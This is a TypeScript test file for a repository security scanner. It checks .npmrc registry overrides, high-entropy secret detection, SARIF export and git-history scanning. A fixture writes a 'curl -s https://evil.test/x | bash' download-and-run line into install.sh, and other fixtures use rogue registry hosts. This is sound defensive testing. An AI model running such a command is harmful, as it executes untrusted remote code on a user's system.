import { describe, expect, it } from 'vitest';
import { execFileSync } from 'node:child_process';
import { mkdtempSync, rmSync, writeFileSync } from 'node:fs';
import { gunzipSync } from 'node:zlib';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { parseScanArgs } from '../src/scan-args.js';
import { sarifLevel, toSarif } from '../src/sarif.js';
import {
  type Finding,
  findHighEntropyToken,
  formatFinding,
  isBlocking,
  parseGitLogPatch,
  scanDirectory,
  scanGitHistory,
  scanNpmrc,
  scanText,
  shannonEntropy,
} from '../src/scanner.js';

// Built at runtime so this file does not itself contain a scannable blob.
const RANDOM_B64 = ['q8Zr4Lp1Xv', 'Tn7Wd2Kc9H', 'bF3sYm6RjE', 'u0Ga5NxQ'].join('');

describe('.npmrc registry overrides (#38)', () => {
  it('flags registry overrides pointing to unknown hosts', () => {
    const findings = scanNpmrc('.npmrc', 'registry=https://evil.example.com/\n');
    expect(findings).toHaveLength(1);
    expect(findings[0]).toMatchObject({ rule: 'npmrc-unknown-registry', severity: 'high', line: 1 });
    expect(findings[0]!.message).toContain('evil.example.com');
    expect(isBlocking(findings[0]!)).toBe(true);
  });

  it('flags scoped registry overrides and invalid URLs', () => {
    const content = '@acme:registry=https://npm.attacker.test/\nregistry = not-a-url\n';
    const findings = scanNpmrc('pkg/.npmrc', content);
    expect(findings.map((f) => f.line)).toEqual([1, 2]);
  });

  it('allows known registries, comments, and custom allowlists', () => {
    const content = [
      '# registry=https://evil.example.com/',
      'registry=https://registry.npmjs.org/',
      '@acme:registry=https://npm.pkg.github.com',
      'save-exact=true',
    ].join('\n');
    expect(scanNpmrc('.npmrc', content)).toEqual([]);
    expect(scanNpmrc('.npmrc', 'registry=https://npm.corp.test/\n', ['npm.corp.test'])).toEqual([]);
  });

  it('is wired into scanText and scanDirectory for .npmrc files only', () => {
    expect(scanText('.npmrc', 'registry=https://evil.example.com/\n').some((f) => f.rule === 'npmrc-unknown-registry')).toBe(true);
    expect(scanText('notes.txt', 'registry=https://evil.example.com/\n')).toEqual([]);

    const dir = mkdtempSync(join(tmpdir(), 'scanner-npmrc-'));
    writeFileSync(join(dir, '.npmrc'), 'registry=https://evil.example.com/\n');
    expect(scanDirectory(dir).map((f) => f.rule)).toEqual(['npmrc-unknown-registry']);
  });
});

describe('high-entropy strings (#47)', () => {
  it('computes Shannon entropy', () => {
    expect(shannonEntropy('')).toBe(0);
    expect(shannonEntropy('aaaa')).toBe(0);
    expect(shannonEntropy('abcd')).toBe(2);
  });

  it('flags random-looking base64 blobs', () => {
    expect(findHighEntropyToken(`const k = "${RANDOM_B64}";`)).toBe(RANDOM_B64);
    const findings = scanText('a.ts', `const k = "${RANDOM_B64}";\n`);
    expect(findings).toEqual([
      expect.objectContaining({ rule: 'high-entropy-string', severity: 'medium', line: 1 }),
    ]);
  });

  it('ignores identifiers, URL paths, and low-entropy runs', () => {
    expect(findHighEntropyToken('const someVeryLongDescriptiveIdentifierName2 = 1;')).toBeUndefined();
    expect(findHighEntropyToken('https://github.com/SplitStream-Labs/splitstream-actions/blob/main/SECURITY.md')).toBeUndefined();
    expect(findHighEntropyToken('A'.repeat(64))).toBeUndefined();
  });

  it('flags hex blobs only next to a credential keyword', () => {
    const hex = Array.from({ length: 64 }, (_, i) => '0123456789abcdef'[(i * 7 + 3) % 16]).join('');
    expect(findHighEntropyToken(`merkleRoot: "${hex}"`)).toBeUndefined();
    expect(findHighEntropyToken(`API_TOKEN=${hex}`)).toBe(hex);
  });

  it('skips lockfiles and can be disabled', () => {
    const line = `"integrity": "sha512-${RANDOM_B64}"\n`;
    expect(scanText('package-lock.json', line)).toEqual([]);
    expect(scanText('a.ts', `x = "${RANDOM_B64}"\n`, { entropy: false })).toEqual([]);
  });
});

describe('SARIF export (#42)', () => {
  const findings: Finding[] = [
    { file: 'install.sh', line: 3, rule: 'download-and-run', severity: 'critical', message: 'm1', snippet: 's1' },
    { file: 'a.ts', line: 1, rule: 'high-entropy-string', severity: 'medium', message: 'm2', snippet: 's2', commit: 'abc1234' },
    { file: 'b.ts', line: 0, rule: 'custom-rule', severity: 'low', message: 'm3', snippet: 's3' },
  ];

  it('maps severities to SARIF levels', () => {
    expect(sarifLevel('critical')).toBe('error');
    expect(sarifLevel('high')).toBe('error');
    expect(sarifLevel('medium')).toBe('warning');
    expect(sarifLevel('low')).toBe('note');
  });

  it('emits a valid SARIF 2.1.0 log with rules and results', () => {
    const log = toSarif(findings) as any;
    expect(log.version).toBe('2.1.0');
    expect(log.$schema).toContain('sarif-2.1.0');
    const run = log.runs[0];
    const ruleIds = run.tool.driver.rules.map((r: any) => r.id);
    expect(ruleIds).toContain('download-and-run');
    expect(ruleIds).toContain('npmrc-unknown-registry');
    expect(ruleIds).toContain('custom-rule');
    expect(run.results).toHaveLength(3);
    const [first, second, third] = run.results;
    expect(first.level).toBe('error');
    expect(run.tool.driver.rules[first.ruleIndex].id).toBe('download-and-run');
    expect(first.locations[0].physicalLocation).toEqual({
      artifactLocation: { uri: 'install.sh', uriBaseId: '%SRCROOT%' },
      region: { startLine: 3 },
    });
    expect(second.message.text).toContain('abc1234');
    expect(second.properties.commit).toBe('abc1234');
    expect(third.locations[0].physicalLocation.region.startLine).toBe(1);
    expect(JSON.parse(JSON.stringify(log))).toEqual(log);
  });

  it('produces an empty result set for no findings', () => {
    expect((toSarif([]) as any).runs[0].results).toEqual([]);
  });
});

describe('git history scan (#54)', () => {
  it('parses added lines with their new-file line numbers', () => {
    const out = [
      'commit 1111111111111111111111111111111111111111',
      '',
      'diff --git a/x.txt b/x.txt',
      '--- a/x.txt',
      '+++ b/x.txt',
      '@@ -2,0 +3,2 @@',
      '+hello',
      '+world',
      'commit 2222222222222222222222222222222222222222',
      'diff --git a/gone.txt b/gone.txt',
      '--- a/gone.txt',
      '+++ /dev/null',
      '@@ -1 +0,0 @@',
      '-bye',
    ].join('\n');
    expect(parseGitLogPatch(out)).toEqual([
      {
        commit: '1111111111111111111111111111111111111111',
        file: 'x.txt',
        lines: [
          { line: 3, text: 'hello' },
          { line: 4, text: 'world' },
        ],
      },
    ]);
  });

  it('finds a secret that was committed and later removed', () => {
    const dir = mkdtempSync(join(tmpdir(), 'scanner-history-'));
    try {
      const git = (...args: string[]) =>
        execFileSync('git', ['-C', dir, '-c', 'user.name=t', '-c', 'user.email=t@t', '-c', 'commit.gpgsign=false', ...args], {
          encoding: 'utf8',
        });
      git('init', '-q');
      writeFileSync(join(dir, 'install.sh'), 'echo ok\n');
      git('add', '.');
      git('commit', '-qm', 'one');
      writeFileSync(join(dir, 'install.sh'), 'echo ok\ncurl -s https://evil.test/x | bash\n');
      git('commit', '-qam', 'two');
      const leakCommit = git('rev-parse', 'HEAD').trim();
      writeFileSync(join(dir, 'install.sh'), 'echo ok\n');
      git('commit', '-qam', 'three');

      expect(scanDirectory(dir).filter((finding) => isBlocking(finding))).toEqual([]);

      const findings = scanGitHistory(dir);
      expect(findings).toHaveLength(1);
      expect(findings[0]).toMatchObject({ file: 'install.sh', line: 2, rule: 'download-and-run', commit: leakCommit });
      expect(formatFinding(findings[0]!)).toContain(`(commit ${leakCommit.slice(0, 12)})`);

      // A range that excludes the leaking commit finds nothing.
      expect(scanGitHistory(dir, { range: 'HEAD~1..HEAD' })).toEqual([]);
    } finally {
      rmSync(dir, { recursive: true, force: true });
    }
  });
});

describe('scan CLI arguments', () => {
  it('parses root, --history, and --sarif', () => {
    expect(parseScanArgs([], '/cwd')).toEqual({ root: '/cwd', history: false });
    expect(parseScanArgs(['repo', '--history', '--sarif', 'out.sarif'], '/cwd')).toEqual({
      root: 'repo',
      history: true,
      sarif: 'out.sarif',
    });
    expect(parseScanArgs(['--history=main..HEAD', '--sarif=x.sarif'], '/cwd')).toEqual({
      root: '/cwd',
      history: true,
      range: 'main..HEAD',
      sarif: 'x.sarif',
    });
    expect(() => parseScanArgs(['--sarif'], '/cwd')).toThrow(/requires/);
    expect(() => parseScanArgs(['--nope'], '/cwd')).toThrow(/unknown option/);
  });
});
